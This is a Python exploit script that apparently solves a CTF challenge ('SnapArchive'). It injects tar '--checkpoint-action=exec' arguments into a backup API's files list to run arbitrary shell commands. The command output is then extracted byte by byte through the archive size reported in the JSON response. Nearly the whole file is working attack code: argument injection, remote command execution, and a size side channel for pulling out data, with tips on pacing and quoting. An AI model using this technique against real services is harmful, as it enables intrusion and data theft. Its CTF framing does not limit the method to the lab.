#!/usr/bin/env python3
"""SnapArchive CTF - tar checkpoint RCE -> archive sizeBytes side-channel reader.

Per-request fresh-ish environment: the checkpoint exec truncates a UNIQUE
archive path to OFF | <payload>, and the JSON response leaks sizeBytes.
Unique archive names per request so concurrent chunks never clash; no
marker-file guard (the command is idempotent across checkpoint firings).

Rules learned the hard way:
  - inner command must NOT contain single quotes (it is wrapped in sh -c '...')
  - never nest $(...) inside $(( )); pass values via "set -- $(...)" + ${N:-0}
  - ${N:-0} syntax: brace AFTER $, colon BEFORE dash — "(${1:-0})" not "(${1}:-0)"
  - each files[] entry max 300 chars; use {ARCH} placeholder for the archive path
  - pace requests; bursts trigger throttled/degraded replies

usage:
  exfil.py num '<sh arithmetic expr>'        # pure arithmetic, no commands
  exfil.py raw '<full inner sh code>'        # debug: prints sizeBytes-OFF
  exfil.py dump '<shell cmd>'                # full stdout of cmd (no single quotes!)
"""
import json
import os
import sys
import time
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor

B = "http://e444b2721a5c2b304de4f20c9f386197.playat.flagyard.com"
OFF = 1 << 52  # keep sparse size far above tar's own output (~2.5 KB)
NB = 6         # bytes per request: OFF + 6 bytes stays under 2**53

_last_req = 0.0
PACE = 2.0  # seconds between requests


def run(inner, timeout=90, retries=4):
    """Run `inner` via sh -c inside tar's checkpoint exec; return archive sizeBytes."""
    global _last_req
    if "'" in inner:
        raise ValueError("inner contains a single quote")
    arch = "/tmp/data/backups/x%s.tar.gz" % os.urandom(4).hex()
    inner = inner.replace("{ARCH}", arch)
    files = ["-b", "1", "--checkpoint=1",
             "--checkpoint-action=exec=sh -c '" + inner + "'",
             "-C", "/", "tmp/data/uploads/readme.txt"]
    if max(len(f) for f in files) > 300:
        raise ValueError("files entry too long: %d" % max(len(f) for f in files))
    name = arch.split("/x", 1)[1][:-7]
    body = json.dumps({"archiveName": "x" + name, "files": files}).encode()
    last = None
    for i in range(retries):
        gap = _last_req + PACE - time.time()
        if gap > 0:
            time.sleep(gap)
        req = urllib.request.Request(B + "/api/backup", data=body,
                                     headers={"content-type": "application/json"})
        try:
            r = json.load(urllib.request.urlopen(req, timeout=timeout))
            _last_req = time.time()
            if r.get("success"):
                return r["archive"]["sizeBytes"]
            last = RuntimeError(str(r.get("error")))
        except urllib.error.HTTPError as e:
            last = RuntimeError("HTTP %d: %s" % (e.code, e.read()[:200]))
        except Exception as e:  # noqa: BLE001 - retries any transport error
            last = e
        time.sleep(1 + i)
    raise last


def num(expr):
    """Evaluate a pure sh arithmetic expression -> int."""
    return run("truncate -s $((%d|%s)) {ARCH};" % (OFF, expr)) - OFF


def setnum(setcmd, arith):
    """Run `setcmd` (may use $(...)), then arithmetic over positional params."""
    return run("%s;truncate -s $((%d|%s)) {ARCH};" % (setcmd, OFF, arith)) - OFF


def _chunk(cmd, off, n, retries=4):
    pipeline = cmd if off == 0 else "%s|tail -c +%d" % (cmd, off + 1)
    setcmd = "set -- $(%s|head -c %d|od -An -tu1)" % (pipeline, n)
    terms = "|".join("(${%d:-0})<<%d" % (i + 1, 8 * (n - 1 - i)) for i in range(n))
    for attempt in range(retries):
        v = setnum(setcmd, terms)
        if v >= 0:
            return v.to_bytes(n, "big")
        time.sleep(2 + 2 * attempt)
    raise RuntimeError("chunk@%d failed after %d tries" % (off, retries))


def dump(cmd, workers=2):
    """Return full stdout of cmd as bytes."""
    total = setnum("set -- $(%s|wc -c)" % cmd, "${1:-0}")
    if total < 0:
        raise RuntimeError("size probe failed (raw %d)" % total)
    out = bytearray(total)
    offs = list(range(0, total, NB))
    with ThreadPoolExecutor(workers) as ex:
        for off, data in zip(offs, ex.map(lambda o: _chunk(cmd, o, min(NB, total - o)), offs)):
            out[off:off + len(data)] = data
    return bytes(out)


def show(b):
    sys.stdout.buffer.write(b.replace(b"\x00", b"\n"))


if __name__ == "__main__":
    mode = sys.argv[1]
    if mode == "num":
        print(num(sys.argv[2]))
    elif mode == "raw":
        print(run(sys.argv[2]) - OFF)
    elif mode == "set":
        print(setnum(sys.argv[2], sys.argv[3]))
    elif mode == "dump":
        show(dump(sys.argv[2]))
    elif mode == "run":
        with ThreadPoolExecutor(len(sys.argv) - 2) as ex:
            for e, v in zip(sys.argv[2:], ex.map(num, sys.argv[2:])):
                print("%-50s = %d" % (e, v))
